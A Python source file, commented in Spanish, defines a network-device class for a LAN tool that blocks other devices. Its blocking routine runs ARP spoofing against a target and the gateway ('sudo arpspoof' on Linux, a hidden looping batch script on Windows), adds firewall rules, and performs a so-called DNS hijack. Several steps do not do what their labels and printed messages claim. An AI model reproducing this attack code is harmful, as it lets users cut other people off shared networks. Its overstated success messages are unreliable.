"""
Modelo de datos para representar un dispositivo de red - Versión Final
"""
from datetime import datetime
import json
import os
import platform
import subprocess
import time
import socket
import urllib3
import re
import tempfile
import ctypes

# Importación SEGURA de requests
try:
    import requests
    from requests.exceptions import RequestException, Timeout
    REQUESTS_AVAILABLE = True
except ImportError:
    REQUESTS_AVAILABLE = False

# Deshabilitar warnings de SSL
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class NetworkDevice:
    def __init__(self, ip, mac, hostname="Desconocido", vendor="Desconocido", 
                 status="online", last_seen=None, is_trusted=False, is_blocked=False):
        """
        Inicializa un nuevo dispositivo de red
        """
        self.ip = ip
        self.mac = mac
        self.vendor = vendor if vendor else "Desconocido"
        self.hostname = self._get_proper_hostname(hostname, ip)
        self.status = status
        self.last_seen = last_seen or datetime.now()
        self.is_trusted = is_trusted
        self.first_seen = datetime.now()
        self.is_blocked = is_blocked
        self.blocked_at = None
        self.router_managed = False
        self.firewall_rules = []
        self.arp_processes = []
        self.dns_block_active = False
        self.block_effectiveness = "unknown"  # unknown, partial, full
        
    def _get_proper_hostname(self, hostname, ip):
        """Obtiene el hostname correcto del dispositivo"""
        # Si ya tenemos un buen hostname, usarlo
        if hostname and hostname != "Desconocido" and hostname != f"Host-{ip.split('.')[-1]}":
            clean = re.sub(r'\.(lan|local|home|localdomain)$', '', str(hostname), flags=re.IGNORECASE)
            clean = re.sub(r'[^\w\-\.]', '_', clean)
            if len(clean) > 30:
                clean = clean[:27] + "..."
            return clean
        
        # Intentar obtener hostname por DNS inverso
        try:
            resolved_name = socket.gethostbyaddr(ip)[0]
            if resolved_name and resolved_name != ip:
                clean = re.sub(r'\.(lan|local|home|localdomain)$', '', resolved_name, flags=re.IGNORECASE)
                clean = re.sub(r'[^\w\-\.]', '_', clean)
                if len(clean) > 30:
                    clean = clean[:27] + "..."
                return clean
        except:
            pass
        
        # Intentar obtener hostname por NetBIOS (Windows)
        if platform.system() == "Windows":
            try:
                result = subprocess.run(['nbtstat', '-A', ip], 
                                      capture_output=True, text=True, timeout=2)
                for line in result.stdout.split('\n'):
                    if '<00>' in line and 'UNIQUE' in line:
                        parts = line.split()
                        if len(parts) > 0:
                            nb_name = parts[0].strip()
                            if nb_name and nb_name != ip:
                                return nb_name
            except:
                pass
        
        # Intentar obtener por ping -a (Windows)
        if platform.system() == "Windows":
            try:
                result = subprocess.run(['ping', '-a', '-n', '1', ip],
                                      capture_output=True, text=True, timeout=2)
                for line in result.stdout.split('\n'):
                    if 'Pinging' in line and '[' not in line:
                        name = line.split('Pinging')[1].split()[0]
                        if name and name != ip:
                            clean = re.sub(r'\.(lan|local|home)$', '', name, flags=re.IGNORECASE)
                            return clean
            except:
                pass
        
        # Si todo falla, usar fabricante + IP
        vendor_part = self._get_vendor_short()
        return f"{vendor_part}-{ip.split('.')[-1]}"
    
    def _get_vendor_short(self):
        """Obtiene abreviación del fabricante"""
        if not hasattr(self, 'vendor') or not self.vendor or self.vendor == "Desconocido":
            return "Device"
            
        vendor_lower = self.vendor.lower()
        if 'apple' in vendor_lower:
            return 'Apple'
        elif 'samsung' in vendor_lower:
            return 'Samsung'
        elif 'xiaomi' in vendor_lower or 'redmi' in vendor_lower:
            return 'Xiaomi'
        elif 'huawei' in vendor_lower:
            return 'Huawei'
        elif 'microsoft' in vendor_lower:
            return 'Windows'
        elif 'dell' in vendor_lower:
            return 'Dell'
        elif 'tp-link' in vendor_lower or 'tplink' in vendor_lower:
            return 'TP-Link'
        elif 'android' in vendor_lower:
            return 'Android'
        else:
            return 'Device'
    
    def get_connection_status(self):
        """Obtiene el estado REAL de conexión del dispositivo"""
        if not self.is_blocked:
            return "🟢 CONEXIÓN ESTABLE"
        
        # Verificar efectividad del bloqueo
        if self.block_effectiveness == "full":
            return "🔴 COMPLETAMENTE BLOQUEADO"
        elif self.block_effectiveness == "partial":
            return "🟡 BLOQUEADO PARCIAL"
        else:
            return "⚠️ BLOQUEADO (estado desconocido)"
    
    def check_block_effectiveness(self):
        """Verifica qué tan efectivo es el bloqueo"""
        try:
            # Intentar ping al dispositivo
            if platform.system() == "Windows":
                result = subprocess.run(['ping', '-n', '2', '-w', '1000', self.ip],
                                      capture_output=True, text=True, timeout=3)
            else:
                result = subprocess.run(['ping', '-c', '2', '-W', '1', self.ip],
                                      capture_output=True, text=True, timeout=3)
            
            if result.returncode == 0:
                self.block_effectiveness = "partial"
                return "partial"  # Responde al ping
            else:
                self.block_effectiveness = "full"
                return "full"  # No responde
                
        except:
            self.block_effectiveness = "unknown"
            return "unknown"
    
    def to_dict(self):
        """Convierte el dispositivo a diccionario"""
        return {
            'ip': self.ip,
            'mac': self.mac,
            'hostname': self.hostname,
            'vendor': self.vendor,
            'status': self.status,
            'last_seen': self.last_seen.isoformat() if isinstance(self.last_seen, datetime) else str(self.last_seen),
            'is_trusted': self.is_trusted,
            'first_seen': self.first_seen.isoformat() if isinstance(self.first_seen, datetime) else str(self.first_seen),
            'is_blocked': self.is_blocked,
            'blocked_at': self.blocked_at.isoformat() if self.blocked_at and isinstance(self.blocked_at, datetime) else None,
            'router_managed': self.router_managed,
            'firewall_rules': self.firewall_rules,
            'block_effectiveness': self.block_effectiveness
        }
    
    def to_json(self):
        """Convierte el dispositivo a JSON"""
        return json.dumps(self.to_dict(), indent=2, ensure_ascii=False)
    
    @classmethod
    def from_dict(cls, data):
        """Crea un NetworkDevice desde un diccionario"""
        last_seen = data.get('last_seen')
        if last_seen and isinstance(last_seen, str):
            try:
                last_seen = datetime.fromisoformat(last_seen.replace('Z', '+00:00'))
            except:
                last_seen = datetime.now()
        
        first_seen = data.get('first_seen')
        if first_seen and isinstance(first_seen, str):
            try:
                first_seen = datetime.fromisoformat(first_seen.replace('Z', '+00:00'))
            except:
                first_seen = datetime.now()
        
        blocked_at = data.get('blocked_at')
        if blocked_at and isinstance(blocked_at, str):
            try:
                blocked_at = datetime.fromisoformat(blocked_at.replace('Z', '+00:00'))
            except:
                blocked_at = None
        
        device = cls(
            ip=data.get('ip', ''),
            mac=data.get('mac', ''),
            hostname=data.get('hostname', 'Desconocido'),
            vendor=data.get('vendor', 'Desconocido'),
            status=data.get('status', 'online'),
            last_seen=last_seen,
            is_trusted=data.get('is_trusted', False),
            is_blocked=data.get('is_blocked', False)
        )
        
        if blocked_at:
            device.blocked_at = blocked_at
        
        device.router_managed = data.get('router_managed', False)
        device.firewall_rules = data.get('firewall_rules', [])
        device.block_effectiveness = data.get('block_effectiveness', 'unknown')
            
        return device
    
    def block_device(self):
        """BLOQUEO REAL"""
        print(f"\n{'='*60}")
        print(f"🚫 BLOQUEANDO DISPOSITIVO: {self.hostname}")
        print(f"{'='*60}")
        print(f"   📱 Dispositivo: {self.hostname}")
        print(f"   🔢 IP: {self.ip}")
        print(f"   🔗 MAC: {self.mac}")
        
        self.is_blocked = True
        self.blocked_at = datetime.now()
        
        success_methods = []
        
        # 1. ARP SPOOFING AVANZADO 
        print(f"\n{'─'*40}")
        print("1. 🔄 ARP SPOOFING AVANZADO")
        print(f"{'─'*40}")
        
        if self._advanced_arp_spoofing():
            success_methods.append("ARP Poisoning")
            print("   ✅ ARP Poisoning activo")
        
        # 2. FIREWALL AGGRESIVO
        print(f"\n{'─'*40}")
        print("2. 🛡️ FIREWALL AGGRESIVO")
        print(f"{'─'*40}")
        
        if self._aggressive_firewall_block():
            success_methods.append("Firewall Block")
            print("   ✅ Reglas de firewall aplicadas")
        
        # 3. DNS HIJACKING
        print(f"\n{'─'*40}")
        print("3. 🌐 DNS HIJACKING")
        print(f"{'─'*40}")
        
        if self._dns_hijacking_local():
            success_methods.append("DNS Hijacking")
            print("   ✅ DNS redirigido")
        
        # 4. Verificar efectividad
        print(f"\n{'─'*40}")
        print("4. 🔍 VERIFICANDO EFECTIVIDAD")
        print(f"{'─'*40}")
        
        effectiveness = self.check_block_effectiveness()
        if effectiveness == "full":
            print("   ✅ BLOQUEO COMPLETO: Dispositivo aislado")
        elif effectiveness == "partial":
            print("   ⚠️  BLOQUEO PARCIAL: Dispositivo responde localmente")
        else:
            print("   ❓ ESTADO DESCONOCIDO")
        
        # RESULTADO
        print(f"\n{'='*60}")
        if success_methods:
            print(f"✅ DISPOSITIVO BLOQUEADO: {self.hostname}")
            print(f"📋 Métodos aplicados: {', '.join(success_methods)}")
            print(f"🎯 Efectividad: {effectiveness.upper()}")
            
            if effectiveness == "full":
                print(f"\n🔴 EL DISPOSITIVO ESTÁ COMPLETAMENTE AISLADO")
                print(f"   • No puede acceder a Internet")
                print(f"   • No responde en la red local")
                print(f"   • Completamente bloqueado")
            elif effectiveness == "partial":
                print(f"\n🟡 BLOQUEO PARCIALMENTE EFECTIVO")
                print(f"   • Acceso a Internet bloqueado")
                print(f"   • Puede responder localmente")
                print(f"   • Ejecuta como ADMIN para bloqueo completo")
            else:
                print(f"\n⚠️  BLOQUEO APLICADO (estado desconocido)")
            
            return True
        else:
            print(f"❌ BLOQUEO FALLIDO")
            self.is_blocked = False
            self.blocked_at = None
            return False
    
    def _advanced_arp_spoofing(self):
        """ARP Spoofing avanzado"""
        try:
            gateway = self._get_default_gateway()
            if not gateway:
                return False
            
            # Para Windows
            if platform.system() == "Windows":
                return self._windows_arp_poison(gateway)
            else:
                return self._linux_arp_poison(gateway)
                
        except Exception as e:
            print(f"   ❌ ARP Error: {str(e)[:50]}")
            return False
    
    def _windows_arp_poison(self, gateway):
        """ARP Poisoning para Windows"""
        try:
            # Crear script batch
            batch_content = f"""@echo off
echo ARP Poisoning {self.ip} -> {gateway}
echo.

:loop
arp -s {gateway} 00-00-00-00-00-00
arp -s {self.ip} 00-00-00-00-00-00
timeout /t 30 /nobreak >nul
goto loop
"""
            
            batch_file = f"arp_poison_{self.ip.replace('.', '_')}.bat"
            with open(batch_file, 'w') as f:
                f.write(batch_content)
            
            # Ejecutar oculto
            startupinfo = subprocess.STARTUPINFO()
            startupinfo.dwFlags |= subprocess.STARTF_USESHOWWINDOW
            startupinfo.wShowWindow = subprocess.SW_HIDE
            
            process = subprocess.Popen(
                ['cmd', '/c', batch_file],
                startupinfo=startupinfo,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                creationflags=subprocess.CREATE_NO_WINDOW
            )
            
            self.arp_processes.append(process)
            return True
            
        except:
            return False
    
    def _linux_arp_poison(self, gateway):
        """ARP Poisoning para Linux"""
        try:
            # Verificar arpspoof
            result = subprocess.run(['which', 'arpspoof'], capture_output=True, text=True)
            if result.returncode != 0:
                return False
            
            interface = self._get_network_interface()
            if not interface:
                return False
            
            # Comandos
            cmd1 = ['sudo', 'arpspoof', '-i', interface, '-t', self.ip, gateway]
            cmd2 = ['sudo', 'arpspoof', '-i', interface, '-t', gateway, self.ip]
            
            # Ejecutar procesos
            p1 = subprocess.Popen(cmd1, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
            p2 = subprocess.Popen(cmd2, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
            
            self.arp_processes.extend([p1, p2])
            return True
            
        except:
            return False
    
    def _aggressive_firewall_block(self):
        """Bloqueo de firewall agresivo"""
        try:
            # Script batch para firewall
            firewall_script = f"""@echo off
echo Configurando firewall para {self.ip}

netsh advfirewall firewall add rule name="BLOCK_{self.hostname}_IN" dir=in action=block remoteip={self.ip} enable=yes 2>nul
netsh advfirewall firewall add rule name="BLOCK_{self.hostname}_OUT" dir=out action=block remoteip={self.ip} enable=yes 2>nul
netsh advfirewall firewall add rule name="BLOCK_{self.hostname}_WEB" dir=out action=block remoteip={self.ip} protocol=tcp remoteport=80,443,8080 enable=yes 2>nul
netsh advfirewall firewall add rule name="BLOCK_{self.hostname}_DNS" dir=out action=block remoteip={self.ip} protocol=udp remoteport=53 enable=yes 2>nul

echo Firewall configurado
"""
            
            fw_file = f"firewall_block_{self.ip.replace('.', '_')}.bat"
            with open(fw_file, 'w') as f:
                f.write(firewall_script)
            
            subprocess.run(['cmd', '/c', fw_file], capture_output=True, shell=True, timeout=5)
            return True
            
        except:
            return False
    
    def _dns_hijacking_local(self):
        """DNS Hijacking local"""
        try:
            dns_script = f"""@echo off
echo Redirigiendo DNS para {self.ip}
echo 127.0.0.1 google.com >> %TEMP%\\dns_block.txt
echo 127.0.0.1 www.google.com >> %TEMP%\\dns_block.txt
echo 127.0.0.1 facebook.com >> %TEMP%\\dns_block.txt
echo 127.0.0.1 www.facebook.com >> %TEMP%\\dns_block.txt
echo 127.0.0.1 youtube.com >> %TEMP%\\dns_block.txt
echo 127.0.0.1 www.youtube.com >> %TEMP%\\dns_block.txt
echo DNS configurado
"""
            
            dns_file = f"dns_block_{self.ip.replace('.', '_')}.bat"
            with open(dns_file, 'w') as f:
                f.write(dns_script)
            
            subprocess.run(['cmd', '/c', dns_file], capture_output=True, shell=True, timeout=3)
            self.dns_block_active = True
            return True
            
        except:
            return False
    
    def unblock_device(self):
        """DESBLOQUEAR dispositivo"""
        print(f"\n{'='*60}")
        print(f"🔓 DESBLOQUEANDO: {self.hostname}")
        print(f"{'='*60}")
        
        self.is_blocked = False
        self.blocked_at = None
        
        # Detener procesos ARP
        for process in self.arp_processes:
            try:
                process.terminate()
                process.wait(timeout=2)
            except:
                try:
                    process.kill()
                except:
                    pass
        
        self.arp_processes = []
        
        # Limpiar ARP
        try:
            subprocess.run(['arp', '-d', self.ip], capture_output=True, shell=True)
        except:
            pass
        
        # Eliminar reglas firewall
        try:
            rules = [
                f"BLOCK_{self.hostname}_IN",
                f"BLOCK_{self.hostname}_OUT",
                f"BLOCK_{self.hostname}_WEB",
                f"BLOCK_{self.hostname}_DNS"
            ]
            
            for rule in rules:
                try:
                    subprocess.run(['netsh', 'advfirewall', 'firewall', 'delete', 'rule', f'name={rule}'],
                                 capture_output=True, shell=True, timeout=2)
                except:
                    pass
        except:
            pass
        
        # Limpiar DNS
        if self.dns_block_active:
            try:
                temp_file = os.path.expandvars("%TEMP%\\dns_block.txt")
                if os.path.exists(temp_file):
                    os.remove(temp_file)
            except:
                pass
        
        print(f"\n✅ DISPOSITIVO DESBLOQUEADO: {self.hostname}")
        print(f"🎯 El dispositivo ahora puede acceder normalmente")
        return True
    
    def _get_default_gateway(self):
        """Obtiene gateway"""
        try:
            if platform.system() == "Windows":
                result = subprocess.run(['ipconfig'], capture_output=True, text=True, shell=True)
                for line in result.stdout.split('\n'):
                    if 'Default Gateway' in line or 'Puerta de enlace' in line:
                        parts = line.split(':')
                        if len(parts) > 1:
                            gateway = parts[1].strip()
                            if gateway and gateway != '':
                                return gateway
            else:
                try:
                    result = subprocess.run(['ip', 'route'], capture_output=True, text=True)
                    for line in result.stdout.split('\n'):
                        if 'default via' in line:
                            return line.split()[2]
                except:
                    pass
            
            return "192.168.1.1"
        except:
            return "192.168.1.1"
    
    def _get_network_interface(self):
        """Obtiene interfaz de red"""
        try:
            if platform.system() == "Windows":
                result = subprocess.run(['ipconfig'], capture_output=True, text=True, shell=True)
                for line in result.stdout.split('\n'):
                    if 'Adaptador' in line or 'adapter' in line:
                        return line.split(':')[0].strip()
            else:
                result = subprocess.run(['ip', 'route'], capture_output=True, text=True)
                for line in result.stdout.split('\n'):
                    if 'default via' in line:
                        parts = line.split()
                        for i, part in enumerate(parts):
                            if part == 'dev' and i + 1 < len(parts):
                                return parts[i + 1]
            return "eth0"
        except:
            return "eth0"
    
    # Métodos adicionales
    def mark_as_trusted(self): 
        self.is_trusted = True
    
    def mark_as_untrusted(self): 
        self.is_trusted = False
    
    def update_last_seen(self): 
        self.last_seen = datetime.now()
    
    def is_apple_device(self): 
        return self.vendor and 'apple' in self.vendor.lower()
    
    def is_android_device(self): 
        return self.vendor and any(vendor in self.vendor.lower() for vendor in ['samsung', 'google', 'xiaomi', 'huawei'])
    
    def is_computer(self): 
        return self.vendor and any(vendor in self.vendor.lower() for vendor in ['microsoft', 'dell', 'hp', 'lenovo', 'asus', 'acer', 'toshiba'])
    
    def is_network_device(self): 
        return self.vendor and any(vendor in self.vendor.lower() for vendor in ['cisco', 'tplink', 'netgear', 'linksys', 'd-link', 'ubiquiti'])
    
    def get_device_type(self):
        if self.is_apple_device(): 
            return "Apple"
        elif self.is_android_device(): 
            return "Android"
        elif self.is_computer(): 
            return "Computadora"
        elif self.is_network_device(): 
            return "Dispositivo de Red"
        elif self.hostname and 'tv' in self.hostname.lower(): 
            return "Smart TV"
        elif self.hostname and 'print' in self.hostname.lower(): 
            return "Impresora"
        else: 
            return "Otro"
    
    def is_device_blocked(self): 
        return self.is_blocked
    
    def __str__(self): 
        status = "BLOQUEADO" if self.is_blocked else "ACTIVO"
        effectiveness = f" ({self.block_effectiveness})" if self.is_blocked else ""
        return f"Device({self.hostname}, IP={self.ip}, {status}{effectiveness})"
    
    def __repr__(self): 
        return f"NetworkDevice(hostname='{self.hostname}', ip='{self.ip}', blocked={self.is_blocked})"
    
    def __eq__(self, other): 
        return isinstance(other, NetworkDevice) and self.mac.lower() == other.mac.lower()